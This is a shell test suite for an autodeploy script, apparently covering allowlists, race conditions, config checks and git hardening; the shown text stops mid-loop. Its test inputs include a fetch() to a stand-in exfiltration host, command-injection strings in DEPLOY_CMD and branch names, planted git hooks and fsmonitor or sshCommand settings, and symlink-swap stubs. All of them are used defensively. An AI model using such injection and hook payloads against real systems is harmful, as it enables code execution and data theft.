#!/bin/sh
# shellcheck disable=SC2016 # stubs and checks pass literal shell code (with $) to child shells on purpose
# Tests for host/bin/autodeploy.sh. No docker, no GitHub, no production: throwaway git repositories and stubs.
# Run: sh tests/test-autodeploy.sh
set -eu

HERE=$(cd "$(dirname "$0")" && pwd)
SCRIPT=${SCRIPT:-$HERE/../host/bin/autodeploy.sh}
TOP=$(mktemp -d "${TMPDIR:-/tmp}/autodeploy-test.XXXXXX")
PASS=0
FAIL=0

export GIT_AUTHOR_NAME=test GIT_AUTHOR_EMAIL=test@example.invalid
export GIT_COMMITTER_NAME=test GIT_COMMITTER_EMAIL=test@example.invalid
export GIT_CONFIG_NOSYSTEM=1

check() { # check <description> <command...>
  d=$1
  shift
  if "$@"; then
    PASS=$((PASS + 1))
    echo "ok   - $d"
  else
    FAIL=$((FAIL + 1))
    echo "FAIL - $d"
  fi
}

# A fresh environment per case:
#   $T/origin.git ... the remote (GitHub) / $T/work ... the workspace (REPO) / $T/prod ... production clone (stub deploy)
#   $T/bare.git ... host-only bare repository / $T/home ... HOME (config at $T/home/.config/autodeploy/test.conf)
setup() {
  T=$(mktemp -d "$TOP/case.XXXXXX")
  : "${T:?}" # never run a case with an empty T (paths would point at /)
  export HOME="$T/home"
  mkdir -p "$HOME"
  git config --global init.defaultBranch main
  git config --global protocol.file.allow always
  git init -q --bare "$T/origin.git"
  git clone -q "$T/origin.git" "$T/work" 2>/dev/null
  mkdir -p "$T/work/web" "$T/work/dev"
  echo "v1" >"$T/work/web/index.html"
  echo "FROM x" >"$T/work/dev/Dockerfile"
  git -C "$T/work" add -A
  git -C "$T/work" commit -q -m init
  git -C "$T/work" push -q origin main
  git clone -q "$T/origin.git" "$T/prod"
  git init -q --bare "$T/bare.git"
  git --git-dir="$T/bare.git" remote add origin "$T/origin.git"
  mkdir -p "$T/work/.deploy"

  # Stubs: the deploy command in the production clone (contract: takes <SHA>, 0 means success), gitleaks, prune
  mkdir -p "$T/prod/deploy"
  cat >"$T/prod/deploy/deploy.sh" <<EOF
#!/bin/sh
echo "\$1" >>"$T/deploy.calls"
pwd >"$T/deploy.cwd"
# SWAP=1: while deploying, the agent replaces .deploy with a symlink to somewhere else
if [ -n "\${SWAP:-}" ]; then rm -r "$T/work/.deploy"; ln -s "$T/elsewhere" "$T/work/.deploy"; fi
[ -n "\${SLOW:-}" ] && sleep "\$SLOW"
exit "\${DEPLOY_EXIT:-0}"
EOF
  cat >"$T/gitleaks" <<'EOF'
#!/bin/sh
exit "${GL_EXIT:-0}"
EOF
  cat >"$T/prune" <<STUB
#!/bin/sh
echo pruned >>"$T/prune.calls"
# PRUNE_SLOW: record whether the result already exists when pruning starts
[ -n "\${PRUNE_SLOW:-}" ] && cat "$T"/work/.deploy/result-* >"$T/prune.seen" 2>/dev/null
exit "\${PRUNE_EXIT:-0}"
STUB
  chmod +x "$T/prod/deploy/deploy.sh" "$T/gitleaks" "$T/prune"
  mkdir -p "$T/elsewhere"
  unset DEPLOY_EXIT GL_EXIT SWAP SLOW PRUNE_EXIT PRUNE_SLOW || true

  # Config file (test values; also exercises the pattern syntax)
  CONF=$HOME/.config/autodeploy/test.conf
  mkdir -p "$HOME/.config/autodeploy"
  cat >"$CONF" <<EOF
REPO=$T/work
PROD=$T/prod
BARE=$T/bare.git
ALLOW="web/ jstest/ docs/ main.go *_test.go BACKLOG.md README.md"
DENY="security.go security_test.go"
URL_CHECK_PATHS="web/"
GITLEAKS_IMAGE=example.invalid/gitleaks:v0
MIN_FREE_KB=1
STATE_DIR=$T/state
GITLEAKS_CMD=$T/gitleaks
PRUNE_CMD=$T/prune
MIN_INTERVAL=0
EOF
  chmod 600 "$CONF"
}

conf() { # conf <line> ... append a line to the config (later lines win)
  printf '%s\n' "$1" >>"$CONF"
}

commit_work() { # commit_work <path> <content>
  mkdir -p "$(dirname "$T/work/$1")"
  printf '%s\n' "$2" >"$T/work/$1"
  git -C "$T/work" add -A
  git -C "$T/work" commit -q -m "change $1"
  git -C "$T/work" rev-parse HEAD
}

# Mark the workspace main as deployed (pushed and checked out in production)
deployed() {
  git -C "$T/work" push -q origin main
  git -C "$T/prod" pull -q --ff-only
}

request() {
  printf '%s\n' "$1" >"$T/work/.deploy/request"
}

run() {
  code=0
  sh "$SCRIPT" test "$@" >"$T/out.log" 2>&1 || code=$?
}

status_of() { # status_of <SHA>
  sed -n 's/.*"status":"\([^"]*\)".*/\1/p' "$T/work/.deploy/result-$1" 2>/dev/null
}
origin_main() {
  git --git-dir="$T/origin.git" rev-parse main
}
json_ok() { # the result is valid JSON with the right sha and status
  jq -e ".sha == \"$1\" and .status == \"ok\"" "$T/work/.deploy/result-$1" >/dev/null
}
no_results() {
  ! ls "$T/work/.deploy"/result-* >/dev/null 2>&1
}
untouched() { # untouched <SHA> ... neither pushed nor deployed
  [ "$(origin_main)" != "$1" ] && [ ! -e "$T/deploy.calls" ]
}
refused() { # exit code 2 and no deploy
  [ "$code" -eq 2 ] && [ ! -e "$T/deploy.calls" ]
}

# ---- cases ----

setup
run
check "no request: does nothing" no_results

setup
request "hello"
run
check "a request that is not a 40-digit hex SHA is ignored" no_results

setup
request "$(printf '%040d' 0 | tr 0 A)"
run
check "an uppercase SHA is not accepted either" no_results

setup
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "success: status is ok" test "$(status_of "$sha")" = ok
check "success: the remote main becomes the SHA" test "$(origin_main)" = "$sha"
check "success: the SHA is passed to the deploy command" test "$(cat "$T/deploy.calls")" = "$sha"
check "success: the deploy command runs inside PROD" test "$(cat "$T/deploy.cwd")" = "$(cd "$T/prod" && pwd)"
check "success: the result is valid JSON" json_ok "$sha"
check "success: no temp files are left" test -z "$(find "$T/work/.deploy" -name '.result.*')"
rm -f "$T/deploy.calls"
run
check "a handled SHA is not deployed again" test ! -e "$T/deploy.calls"

setup
old=$(commit_work web/index.html v2)
new=$(commit_work web/index.html v3)
request "$old"
run
check "a SHA that is not the workspace head is fail" test "$(status_of "$old")" = fail
check "a SHA that is not the workspace head is not pushed" test "$(origin_main)" != "$old"
: "$new"

for p in dev/Dockerfile deploy/deploy.sh Dockerfile docker-compose.yml compose.yaml docker-compose.override.yml compose.override.yaml \
  .dockerignore .gitattributes .gitmodules go.work .github/workflows/x.yml tools/gen/main.go unknown.txt \
  deploy/x_test.go dev/x_test.go .claude/x_test.go tools/gen/x_test.go new.go \
  .claude/settings.json go.mod .gitignore CLAUDE.md AGENTS.md; do
  setup
  sha=$(commit_work "$p" changed)
  request "$sha"
  run
  check "a change outside the allowlist ($p) is needs-human" test "$(status_of "$sha")" = needs-human
  check "a change to $p is neither pushed nor deployed" untouched "$sha"
done

for p in web/x.js web/x_test.go docs/specs/999-x.md main.go foo_test.go jstest/a.test.js BACKLOG.md README.md; do
  setup
  sha=$(commit_work "$p" changed)
  request "$sha"
  run
  check "a change inside the allowlist ($p) is ok" test "$(status_of "$sha")" = ok
done

setup
git -C "$T/work" mv dev/Dockerfile web/moved
git -C "$T/work" commit -q -m mv
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a rename from outside into the allowlist is needs-human" test "$(status_of "$sha")" = needs-human

setup
nl='
'
sha=$(commit_work "web/a${nl}b" x)
request "$sha"
run
check "a file name containing a newline is needs-human" test "$(status_of "$sha")" = needs-human

setup
sha=$(commit_work dev/Dockerfile reviewed)
run --reviewed "$sha"
check "--reviewed: a change outside the allowlist is ok once a human reviewed it" test "$(status_of "$sha")" = ok
check "--reviewed: pushes and passes the SHA to the deploy command" sh -c "[ \"$(origin_main)\" = \"$sha\" ] && [ \"\$(cat '$T/deploy.calls')\" = \"$sha\" ]"

setup
run --reviewed "nope"
check "--reviewed: an invalid SHA exits with 2" test "$code" -eq 2

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export GL_EXIT=1
run
check "gitleaks finding: fail" test "$(status_of "$sha")" = fail
check "gitleaks finding: nothing is pushed" test "$(origin_main)" != "$sha"

setup
git clone -q "$T/origin.git" "$T/other"
(cd "$T/other" && echo x >other.txt && git add -A && git commit -q -m other && git push -q origin main)
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "someone pushed to the remote first: needs-human" test "$(status_of "$sha")" = needs-human

setup
sha=$(commit_work web/index.html v2)
request "$sha"
run --dry-run
check "--dry-run: writes no result file (the real request stays unhandled)" no_results
check "--dry-run: logs the verdict" grep -q "dry-run verdict: dry-run" "$T/out.log"
check "--dry-run: does not count as an attempt" test ! -e "$T/state/attempts-$sha"
check "--dry-run: neither pushes nor deploys" untouched "$sha"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export DEPLOY_EXIT=1
run
check "the deploy command fails: fail" test "$(status_of "$sha")" = fail

setup
sha=$(commit_work web/index.html v2)
request "$sha"
mkdir -p "$T/state"
(
  flock -n 9
  run
) 9>"$T/state/lock"
check "while another autodeploy runs, does nothing" no_results

setup
sha=$(commit_work web/index.html v2)
rm -r "$T/work/.deploy"
ln -s "$T/elsewhere" "$T/work/.deploy"
printf '%s\n' "$sha" >"$T/elsewhere/request"
run
check ".deploy is a symlink: does nothing" test -z "$(find "$T/elsewhere" -name 'result*')"

setup
sha=$(commit_work web/index.html v2)
printf '%s\n' "$sha" >"$T/target"
rm -f "$T/work/.deploy/request"
ln -s "$T/target" "$T/work/.deploy/request"
run
check "request is a symlink: does nothing" no_results

setup
sha=$(commit_work web/index.html v2)
request "$sha"
mkdir -p "$T/state"
echo 2 >"$T/state/attempts-$sha"
run
check "after MAX_ATTEMPTS, gives up" sh -c "[ ! -e '$T/deploy.calls' ] && [ ! -e '$T/work/.deploy/result-$sha' ]"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
mkdir "$T/work/.deploy/result-$sha"
run
check "a directory at the result path counts as handled" test ! -e "$T/deploy.calls"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export SWAP=1
run
check ".deploy swapped for a symlink during deploy: no result is written through it" test -z "$(ls -A "$T/elsewhere")"

# Interpose at the copy boundary to make the name swap deterministic.
for attack in symlink hardlink after-copy failed-copy; do
  setup
  sha=$(commit_work web/index.html v2)
  request "$sha"
  mkdir "$T/bin"
  echo intact >"$T/victim"
  cat >"$T/bin/cp" <<'STUB'
#!/bin/sh
set -eu
for dest do :; done
case "$dest" in
  */.deploy/.result.*)
    echo called >"$HOME/../copy.called"
    victim=$HOME/../victim
    case "$ATTACK" in
      symlink) ln -s "$victim" "$dest" ;;
      hardlink) ln "$victim" "$dest" ;;
      after-copy) "$REAL_CP" "$@"; ln -sfT "$victim" "$dest"; exit 0 ;;
      failed-copy) echo partial >"$dest"; exit 1 ;;
    esac ;;
esac
exec "$REAL_CP" "$@"
STUB
  chmod +x "$T/bin/cp"
  real_cp=$(command -v cp)
  REAL_CP=$real_cp ATTACK=$attack PATH="$T/bin:$PATH" run
  check "$attack: exercised staging" test -f "$T/copy.called"
  check "$attack: unrelated host file unchanged" test "$(cat "$T/victim")" = intact
  check "$attack: no temporary files" test -z "$(find "$T/work/.deploy" "$T/state" -name '.result.*' -o -name 'result.*')"
  case "$attack" in
    symlink|hardlink) check "$attack: valid result" json_ok "$sha" ;;
    *) check "$attack: no partial or linked result" no_results ;;
  esac
done

setup
sha=$(commit_work web/index.html v2)
rm -f "$T/work/.deploy/request"
mkfifo "$T/work/.deploy/request"
fifo=0
timeout 20 sh "$SCRIPT" test >/dev/null 2>&1 || fifo=$?
check "request is a FIFO: does not block" test "$fifo" -eq 0

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export SLOW=3
sh "$SCRIPT" test >"$T/out.log" 2>&1 &
pid=$!
sleep 1
kill -TERM "$pid"
wait "$pid" 2>/dev/null || true
check "SIGTERM in the middle: still writes a fail result" test "$(status_of "$sha")" = fail

setup
sha=$(commit_work web/index.html v2)
request "$sha"
conf MIN_FREE_KB=999999999999
run
check "free disk space below the minimum: needs-human" test "$(status_of "$sha")" = needs-human
check "free disk space below the minimum: the reason says how much is free" grep -q '"reason":"only [0-9]*MB of free disk space' "$T/work/.deploy/result-$sha"
check "free disk space below the minimum: neither pushes nor deploys" untouched "$sha"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "after a successful deploy, prunes the build cache" test -s "$T/prune.calls"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export PRUNE_EXIT=1
run
check "a failing prune keeps the result ok" test "$(status_of "$sha")" = ok

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export DEPLOY_EXIT=1
run
check "after a failed deploy, does not prune" test ! -e "$T/prune.calls"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
export PRUNE_SLOW=1
run
check "the ok result is written before pruning" grep -q '"status":"ok"' "$T/prune.seen"

setup
sha=$(commit_work web/index.html v2)
request "$sha"
# A git whose diff fails (standing in for OOM and the like)
mkdir -p "$T/fakebin"
printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = diff ] && exit 1; done\nexec %s "$@"\n' "$(command -v git)" >"$T/fakebin/git"
chmod +x "$T/fakebin/git"
PATH="$T/fakebin:$PATH" run
check "listing the changes fails: fail (the allowlist check is not skipped)" test "$(status_of "$sha")" = fail
check "listing the changes fails: nothing is pushed" test "$(origin_main)" != "$sha"

# ---- DEPLOY_CMD / BRANCH / REMOTE ----
setup
mkdir -p "$T/prod/scripts"
cat >"$T/prod/scripts/release" <<EOF
#!/bin/sh
echo "\$1 \$2" >"$T/release.calls"
EOF
chmod +x "$T/prod/scripts/release"
conf 'DEPLOY_CMD="scripts/release --fast"'
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "DEPLOY_CMD: runs the configured command in PROD with the SHA as the last argument" test "$(cat "$T/release.calls" 2>/dev/null)" = "--fast $sha"
check "DEPLOY_CMD: the default deploy/deploy.sh is not called" test ! -e "$T/deploy.calls"
check "DEPLOY_CMD: ok" test "$(status_of "$sha")" = ok

setup
git -C "$T/work" switch -q -c release
git -C "$T/work" push -q origin release
git -C "$T/prod" fetch -q origin && git -C "$T/prod" switch -q release
conf BRANCH=release
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "BRANCH: takes and pushes the configured branch" sh -c "[ \"$(status_of "$sha")\" = ok ] && [ \"\$(git --git-dir='$T/origin.git' rev-parse release)\" = '$sha' ]"
check "BRANCH: main on the remote is not touched" test "$(origin_main)" != "$sha"

for b in "a b" "-x" "a..b" 'x;y'; do
  setup
  conf "BRANCH='$b'"
  sha=$(commit_work web/index.html v2)
  request "$sha"
  run
  check "BRANCH '$b' is refused (exit 2, no deploy)" refused
done

setup
conf "REMOTE='-oops'"
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "an odd REMOTE is refused (exit 2, no deploy)" refused

# ---- config file ----
setup
sha=$(commit_work web/index.html v2)
request "$sha"
rm "$CONF"
run
check "no config file: exit 2, does nothing" refused
check "no config file: writes no result" no_results

for m in 666 620 602; do
  setup
  sha=$(commit_work web/index.html v2)
  request "$sha"
  chmod "$m" "$CONF"
  run
  check "config writable by others ($m): not read, exit 2" refused
done

setup
sha=$(commit_work web/index.html v2)
request "$sha"
chmod 640 "$CONF"
run
check "config with mode 640 is read" test "$(status_of "$sha")" = ok

setup
sha=$(commit_work web/index.html v2)
request "$sha"
mv "$CONF" "$T/real.conf"
ln -s "$T/real.conf" "$CONF"
run
check "config is a symlink: not read, exit 2" refused

setup
sha=$(commit_work web/index.html v2)
request "$sha"
grep -v '^ALLOW=' "$CONF" >"$T/c" && cat "$T/c" >"$CONF"
run
check "config without a required value (ALLOW): exit 2" refused

for n in "" "../test" "Test" "a/b" "-x" "a b" "x.y"; do
  setup
  sha=$(commit_work web/index.html v2)
  request "$sha"
  # Put a config file with that name in place, so only the name check can stop it
  if [ -n "$n" ] && [ "$n" != "-x" ]; then
    mkdir -p "$(dirname "$HOME/.config/autodeploy/$n.conf")"
    cp "$CONF" "$HOME/.config/autodeploy/$n.conf"
  fi
  code=0
  sh "$SCRIPT" "$n" >"$T/out.log" 2>&1 || code=$?
  check "name '$n' is refused (exit 2, no deploy)" refused
done

setup
code=0
sh "$SCRIPT" >"$T/out.log" 2>&1 || code=$?
check "no name: exit 2" test "$code" -eq 2

setup
sha=$(commit_work web/index.html v2)
request "$sha"
cp "$CONF" "$HOME/.config/autodeploy/other.conf"
sed -i "s|^REPO=.*|REPO=$T/nowhere|" "$HOME/.config/autodeploy/other.conf"
code=0
sh "$SCRIPT" other >"$T/out.log" 2>&1 || code=$?
check "each name reads its own config (other points elsewhere, so nothing happens)" sh -c "[ $code -eq 0 ] && [ ! -e '$T/deploy.calls' ]"

# ---- DENY and patterns ----
for p in security.go security_test.go; do
  setup
  sha=$(commit_work "$p" changed)
  request "$sha"
  run
  check "DENY: $p is needs-human even though it matches ALLOW" test "$(status_of "$sha")" = needs-human
  check "DENY: $p is neither pushed nor deployed" untouched "$sha"
done

setup
conf 'DENY='
sha=$(commit_work security_test.go changed)
request "$sha"
run
check "empty DENY: security_test.go matches *_test.go and is ok" test "$(status_of "$sha")" = ok

setup
conf 'ALLOW="web/*.js"'
sha=$(commit_work web/a.js x)
request "$sha"
run
check "a pattern with / matches the whole path (web/*.js: web/a.js is ok)" test "$(status_of "$sha")" = ok
setup
conf 'ALLOW="web/*.js"'
sha=$(commit_work web/a.css x)
request "$sha"
run
check "a pattern with / matches the whole path (web/*.js: web/a.css is needs-human)" test "$(status_of "$sha")" = needs-human

setup
conf 'ALLOW="*"'
sha=$(commit_work sub/x.txt x)
request "$sha"
run
check "a pattern without / (*) matches the repository root only" test "$(status_of "$sha")" = needs-human

# ---- external URLs ----
setup
sha=$(commit_work web/x.js "fetch('https://evil.example/collect')")
request "$sha"
run
check "a new external URL under web/: needs-human" test "$(status_of "$sha")" = needs-human
check "a new external URL: neither pushed nor deployed" untouched "$sha"
check "the new URL is logged" grep -q 'https://evil.example/collect' "$T/out.log"

setup
sha=$(commit_work web/x.js "location.href = 'http://plain.example/'")
request "$sha"
run
check "a new http:// URL under web/ is needs-human too" test "$(status_of "$sha")" = needs-human

setup
commit_work web/about.html '<a href="https://example.org/license">license</a> v1' >/dev/null
deployed
sha=$(commit_work web/about.html '<a href="https://example.org/license">license</a> v2')
request "$sha"
run
check "an existing external URL is ok" test "$(status_of "$sha")" = ok

setup
commit_work web/about.html 'https://example.org/a' >/dev/null
deployed
sha=$(commit_work web/about.html 'removed')
request "$sha"
run
check "removing an external URL is ok" test "$(status_of "$sha")" = ok

setup
commit_work web/about.html 'https://example.org/a' >/dev/null
deployed
sha=$(commit_work web/other.html 'https://example.org/a')
request "$sha"
run
check "the same URL in another file is ok (the URL sets are compared)" test "$(status_of "$sha")" = ok

setup
printf 'x\000y\nfetch("https://evil.example/nul")\n' >"$T/work/web/nul.js"
git -C "$T/work" add -A
git -C "$T/work" commit -q -m nul
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a URL in a file with NUL bytes (binary) is found too: needs-human" test "$(status_of "$sha")" = needs-human

setup
conf 'URL_CHECK_PATHS='
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "empty URL_CHECK_PATHS: a note is logged" grep -q 'URL_CHECK_PATHS is empty' "$T/out.log"

setup
sha=$(commit_work docs/specs/x.md "see https://developer.mozilla.org/")
request "$sha"
run
check "a URL outside URL_CHECK_PATHS (docs/) is ok" test "$(status_of "$sha")" = ok

setup
conf 'URL_CHECK_PATHS='
sha=$(commit_work web/x.js "https://evil.example/")
request "$sha"
run
check "empty URL_CHECK_PATHS: URLs are not checked" test "$(status_of "$sha")" = ok

setup
sha=$(commit_work web/x.js "https://evil.example/")
run --reviewed "$sha"
check "--reviewed: a new external URL is ok once a human reviewed it" test "$(status_of "$sha")" = ok

# ---- review findings: history shape, links, alternates ----
setup
git -C "$T/work" switch -q -c side
commit_work web/side.html side >/dev/null
git -C "$T/work" switch -q main
commit_work web/main.html main >/dev/null
git -C "$T/work" merge -q --no-ff -m merge side
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a merge commit since the last deploy is needs-human" test "$(status_of "$sha")" = needs-human
check "a merge commit is neither pushed nor deployed" untouched "$sha"

setup
commit_work dev/Dockerfile "added on the way" >/dev/null
git -C "$T/work" checkout -q HEAD~1 -- dev/Dockerfile
git -C "$T/work" commit -q -m "revert it"
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a file outside the allowlist changed and changed back on the way is needs-human" test "$(status_of "$sha")" = needs-human

setup
ln -s ../dev/Dockerfile "$T/work/web/link"
git -C "$T/work" add -A
git -C "$T/work" commit -q -m link
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a new symbolic link inside the allowlist is needs-human" test "$(status_of "$sha")" = needs-human

setup
blob=$(git -C "$T/work" rev-parse HEAD)
git -C "$T/work" update-index --add --cacheinfo "160000,$blob,web/sub"
git -C "$T/work" commit -q -m gitlink
sha=$(git -C "$T/work" rev-parse HEAD)
request "$sha"
run
check "a new submodule (gitlink) inside the allowlist is needs-human" test "$(status_of "$sha")" = needs-human

setup
ln -s ../dev/Dockerfile "$T/work/web/link"
git -C "$T/work" add -A
git -C "$T/work" commit -q -m link
sha=$(git -C "$T/work" rev-parse HEAD)
run --reviewed "$sha"
check "--reviewed: a symbolic link is ok once a human reviewed it" test "$(status_of "$sha")" = ok

setup
sha=$(commit_work web/index.html v2)
mkdir -p "$T/work/.git/objects/info"
echo "$T/origin.git/objects" >"$T/work/.git/objects/info/alternates"
request "$sha"
run
check "a workspace using alternates is fail" test "$(status_of "$sha")" = fail
check "a workspace using alternates is neither pushed nor deployed" untouched "$sha"

setup
nl='
'
sha=$(commit_work "docs/z${nl}" x)
request "$sha"
run
check "a file name ending with a newline is needs-human" test "$(status_of "$sha")" = needs-human

setup
sha=$(commit_work web/sub/security.go changed)
request "$sha"
run
check "DENY: a pattern without / also matches deeper (web/sub/security.go)" test "$(status_of "$sha")" = needs-human

setup
conf 'ALLOW="web/ *_test.go"'
sha=$(commit_work web/x_test.go changed)
request "$sha"
run
check "ALLOW: a pattern without / matches the root only; deeper files go through web/" test "$(status_of "$sha")" = ok

# ---- made-up requests and the rate limit ----
setup
commit_work web/index.html v2 >/dev/null
fake=$(printf '%040d' 0 | tr 0 b)
request "$fake"
run
check "a made-up SHA is fail" test "$(status_of "$fake")" = fail
check "a made-up SHA does not count as an attempt" test ! -e "$T/state/attempts-$fake"
check "a made-up SHA does not reach the remote" sh -c "! git --git-dir='$T/bare.git' rev-parse --verify -q refs/remotes/origin/main >/dev/null"

setup
conf MIN_INTERVAL=3600
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "MIN_INTERVAL: the first deploy goes ahead" test "$(status_of "$sha")" = ok
sha2=$(commit_work web/index.html v3)
request "$sha2"
run
check "MIN_INTERVAL: a second request within the interval writes no result" test ! -e "$T/work/.deploy/result-$sha2"
check "MIN_INTERVAL: the second request stays for later" test "$(cat "$T/work/.deploy/request")" = "$sha2"
check "MIN_INTERVAL: and is not deployed" test "$(origin_main)" = "$sha"

setup
mkdir -p "$T/state"
for i in 1 2 3; do printf '1\n' >"$T/state/attempts-$(printf '%040d' "$i")"; done
touch -d '40 days ago' "$T/state/attempts-$(printf '%040d' 1)"
run
check "attempt counters older than 30 days are removed" sh -c "[ ! -e '$T/state/attempts-$(printf '%040d' 1)' ] && [ -e '$T/state/attempts-$(printf '%040d' 2)' ]"

# ---- config values ----
for line in 'MIN_FREE_KB=abc' 'MAX_ATTEMPTS=x' 'MIN_INTERVAL=1m' 'MIN_FREE_KB=-1' 'REPO=relative/work' 'PROD=prod' \
  'BARE=/tmp/a:b' 'BARE=/tmp/a,b' 'STATE_DIR=state' 'DISK_PATH=data'; do
  setup
  sha=$(commit_work web/index.html v2)
  request "$sha"
  conf "$line"
  run
  check "config $line is refused (exit 2, no deploy)" refused
done

setup
grep -v '^ALLOW=' "$CONF" >"$T/c" && cat "$T/c" >"$CONF"
sha=$(commit_work web/index.html v2)
request "$sha"
code=0
ALLOW='*' sh "$SCRIPT" test >"$T/out.log" 2>&1 || code=$?
check "ALLOW in the environment is ignored (only the config file counts)" refused

# ---- DEPLOY_CMD is split on spaces only ----
setup
mkdir -p "$T/prod/scripts"
printf '#!/bin/sh\nfor a in "$@"; do printf "[%%s]" "$a"; done >"%s/args.out"\n' "$T" >"$T/prod/scripts/args"
chmod +x "$T/prod/scripts/args"
touch "$T/prod/evil1" "$T/prod/evil2"
conf "DEPLOY_CMD='scripts/args evil* ; touch $T/pwned-deploy \$(id) |'"
sha=$(commit_work web/index.html v2)
request "$sha"
run
check "DEPLOY_CMD: glob characters are not expanded" grep -qF '[evil*]' "$T/args.out"
check "DEPLOY_CMD: ; | \$() are passed as literal arguments, not run" sh -c "grep -qF '[;][touch]' '$T/args.out' && grep -qF '[\$(id)][|]' '$T/args.out' && [ ! -e '$T/pwned-deploy' ]"
check "DEPLOY_CMD: the SHA is still the last argument" grep -qF "[$sha]" "$T/args.out"

# ---- hooks and config planted in the workspace must not run with host privileges ----
setup
sha=$(commit_work web/index.html v2)
for h in pre-push post-checkout reference-transaction pre-auto-gc post-merge; do
  printf '#!/bin/sh\ntouch "%s/pwned-%s"\n' "$T" "$h" >"$T/work/.git/hooks/$h"
  chmod +x "$T/work/.git/hooks/$h"
done
git -C "$T/work" config core.fsmonitor "touch $T/pwned-fsmonitor; false"
git -C "$T/work" config core.sshCommand "touch $T/pwned-ssh; false"
git -C "$T/work" config uploadpack.packObjectsHook "touch $T/pwned-packhook;"
request "$sha"
run
check "planted hooks: the deploy still ends ok" test "$(status_of "$sha")" = ok
check "planted hooks: no hook or config command from the workspace ran" test -z "$(find "$T" -maxdepth 1 -name 'pwned-*')"

if [ "$(id -u)" = 0 ] || [ "$(id -g)" = 0 ]; then
  echo "skip: backlog sync requires non-root UID and GID"
else
# Run the isolated shell against disposable repositories with Docker stubbed.
setup
git -C "$T/work" remote remove origin
echo '.deploy/' >>"$T/work/.git/info/exclude"
echo 'deploy/' >>"$T/prod/.git/info/exclude"
mkdir "$T/bin"
cat >"$T/bin/docker" <<'STUB'
#!/bin/sh
set -eu
if [ "$3" = info ]; then echo '[]'; exit 0; fi
case " $* " in
  *" image "*) case " $* " in *" --security-opt label=level:s0:c1,c2 "*) ;; *) exit 2 ;; esac ;;
esac
case " $* " in
  *" --network=none "*" --entrypoint /bin/sh "*) [ "$3" = run ] || exit 2 ;;
  *) exit 2 ;;
esac
while [ "$1" != --entrypoint ]; do shift; done
shift 3
cd "$TEST_WORK"
exec sh "$@"
STUB
chmod +x "$T/bin/docker"
export TEST_WORK="$T/work"
sync_test() {
  PATH="$T/bin:$PATH" sh "$SCRIPT" test --sync-backlog "$T/work" image label=level:s0:c1,c2
}
conf 'DEPLOY_CMD="sh deploy/release.sh"'
cat >"$T/prod/deploy/release.sh" <<'STUB'
set -eu
test "${DEPLOY_EXIT:-0}" = 0
git fetch -q origin main
before=$(git rev-parse HEAD)
git checkout -q --detach "$1"
echo secret-marker
if [ -e ../slow ]; then
  trap 'sleep 0.2; git checkout -q --detach "$before"; touch ../rolled-back; exit 143' TERM
  touch ../started
  sleep 30
fi
test ! -e ../crash || exit 1
echo "$1" >>../calls
STUB
git clone -q "$T/origin.git" "$T/pr"
echo task >"$T/pr/BACKLOG.md"
git -C "$T/pr" add .
git -C "$T/pr" commit -qm backlog
git -C "$T/pr" push -q origin main
new=$(git -C "$T/pr" rev-parse HEAD)
old=$(git -C "$T/work" rev-parse HEAD)
echo "$old" >"$T/work/.deploy/request"
mkdir -m 700 "$T/profile" "$HOME/.config/autoloop" "$HOME/.config/autoloop/projects" "$T/work/.autoloop"
touch "$T/work/.autoloop/autoloop.sh" "$T/work/.autoloop/codex-cycle.sh" "$T/work/.autoloop/config"
echo '.autoloop/' >>"$T/work/.git/info/exclude"
project=$HOME/.config/autoloop/projects/test.json
printf '{"codex":{"workspace":"%s/work","state":"%s/profile","image":"sha256:%064d"}}\n' "$T" "$T" 1 >"$project"
chmod 600 "$project"
launcher=$HERE/../run.sh
sync_stop() {
  if PATH="$T/bin:$PATH" "$launcher" --agent codex --project test --sync-backlog >"$T/screen" 2>&1; then exit 1; fi
  check "sync: $1" grep -Fq "backlog sync stopped: $1" "$T/screen"
  if grep -q secret-marker "$T/screen"; then exit 1; fi
}
sync_stop "pending request"
touch "$T/work/.deploy/result-$old"
if GL_EXIT=1 sync_test; then exit 1; fi
touch "$T/work/local"
sync_stop "uncommitted workspace changes"
rm "$T/work/local"
git -C "$T/work" commit -qm local --allow-empty
local_sha=$(git -C "$T/work" rev-parse HEAD)
sync_stop "unreleased workspace commits and upstream advanced"
check "sync: local preserved" test "$(git -C "$T/work" rev-parse HEAD)" = "$local_sha"
check "sync: upstream preserved" test "$(git --git-dir="$T/origin.git" rev-parse main)" = "$new"
git -C "$T/work" checkout -qb retry "$old"
git -C "$T/work" branch -m main saved
git -C "$T/work" branch -m main

touch "$T/slow"
for mode in interrupt timeout; do
  seconds=20
  if [ "$mode" = timeout ]; then seconds=3; fi
  PATH="$T/bin:$PATH" "$launcher" --agent codex --project test --sync-backlog --timeout "$seconds" >"$T/screen" 2>&1 &
  pid=$!
  for i in $(seq 1 100); do
    [ ! -f "$T/started" ] || break
    sleep 0.05
  done
  test -f "$T/started" || { cat "$T/screen"; exit 1; }
  if [ "$mode" = interrupt ]; then kill -INT "$pid"; fi
  status=0
  wait "$pid" || status=$?
  case "$mode:$status" in interrupt:1|timeout:124) ;; *) cat "$T/screen"; exit 1 ;; esac
  # Nobody knows whether a deployment that was cut off had failed before, so it counts as failed.
  if [ "$mode" = interrupt ]; then
    check "sync: interrupted deploy is a failure" grep -Fq "backlog sync stopped: deploy failed" "$T/screen"
  fi
